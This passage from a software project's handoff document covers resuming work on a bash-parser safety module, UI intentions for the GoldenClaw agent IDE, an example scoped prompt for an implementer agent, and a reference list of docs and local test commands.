## 9. Bash Parser Phase 2 Resumption Plan

When you are ready to return to Phase 2:

1. `git checkout stage3-hub-manager`.
2. Reread:
   - `CURRENT_WORK_STATUS.md`.
   - `docs/superpowers/plans/2026-05-18-bash-parser.md`.
3. Run:
   - `bun test tests/ash/safety/bash-parser/*.test.ts`.
4. Task 4:
   - Port `parseForSecurityFromAst` + its transitive closure from Claude Code `ast.ts`/`parser.ts`.
   - Strict verbatim port; no new external deps.
   - Write tests in `tests/ash/safety/bash-parser/security-extract.test.ts` first.
   - Integrate into `src/ash-core/safety/bash-parser/security-extract.ts` and export via `index.ts`.
5. Then implement Task 5 (`performance.test.ts`) and Task 6 (`index.ts` public surface integration) as per plan.

---

## 10. GoldenClaw UI Intentions & Priority

The intended UI is defined in:

- `docs/prompts-and-agent-specs/EVENTUAL-future_ui_intentions.md`.

Key points:

- GoldenClaw is an **operator-first agent IDE**, not a decorative dashboard.
- UI should:

  - Make system state understandable.
  - Make configuration correct and inspectable.
  - Provide copyable, prompt-ready context for external agents.

- Top-level workspaces (future):

  - Workspace
  - RouterGateway
  - SwarmCommander
  - MemoryVault
  - SystemHealth

- Architecture:

  - Main pane: primary workspace.
  - Left nav: workspace selection.
  - Right contextual rail: collapsible panel for Docs, Config, Audit, Logs.
  - Global command palette (“Omni-Claw”) for search/actions.

**Priority statement:**

- **Functionality and proof are the main priority.**  
  Categorical-superiority e2e and bash parser correctness must be achieved first.
- UI work should:
  - **Respect** `EVENTUAL-future_ui_intentions.md`.
  - Avoid breaking or hiding functional guarantees.
  - Leave room in layout and components to implement the future intentions without redesigning from scratch.

As phases advance, work-status files should briefly mention any UI changes and whether they align with the eventual intentions (but should not claim full UI completion).

---

## 11. How to Present This Document to Claude

Example prompt:

> You are the implementer agent resuming ASH Phase 5 on branch `feature/ash-bridge-v1`.  
> First, open and read `docs/agent-docs/ASH-Implementer-Handoff-Workflow.md` in full.  
> Then, without changing any code, do the “Completion State Verification Gate” steps from Section 6:  
> (1) run `git branch --show-current`, `git status -sb`, and `git log --oneline -n 6` and summarize;  
> (2) reread the Phase 5 resume snapshot in Section 5 and `docs/phase5-proof-contract.md` and summarize SUB‑A–SUB‑D, remaining SUB‑E and SUB‑F, and the 8 unimplemented Bun e2e tests under `ash categorical superiority — e2e` in `.facts`;  
> (3) run the 5 baseline test suites and summarize counts, including the expected failure of `test_deferred_ledger_in_sync`.  
> Do not modify any code until you have written a clear, accurate state digest and I explicitly confirm it.  
> After I confirm, implement SUB‑E and then SUB‑F exactly as described in Sections 5 and 8, keeping all tests green and updating `.facts` honestly.  
> Stop after tests are green and the final Phase 5 work-status file is written; do not push the branch or modify any other project areas.

For bash-parser work, swap in the Phase 2 branch and scope.

---

## 12. Appendix: File & Suite Reference

**Key docs:**

- `AGENTIC_CONTRACT.md`
- `AGENTS.md`
- `.facts`
- `SESSION_RESUME_PRIMER.md`
- `CURRENT_WORK_STATUS.md`
- `work-status-2026-05-22_233000-phase4-bridge-complete.md`
- `docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md`
- `docs/phase5-proof-contract.md`
- `docs/prompts-and-agent-specs/EVENTUAL-future_ui_intentions.md`

**Key commands:**

```bash
# Phase 5 context
bun test tests/ash tests/ui
cd stack/ai-hub-manager/frontend && npm test -- --run
cd stack/ai-hub-manager && uv run pytest tests/backend -q
cd stack/ai-hub-manager && uv run pytest ../../tests/integration -q
cd stack/ai-hub-manager && uv run pytest ../../tests/e2e -v

# Playwright (after SUB-E)
cd stack/ai-hub-manager/frontend && npx playwright test
```

---

**Resumed by:** future session.  
**Confidence to resume:** high. All critical decisions are grounded and recorded; current state is fully captured above.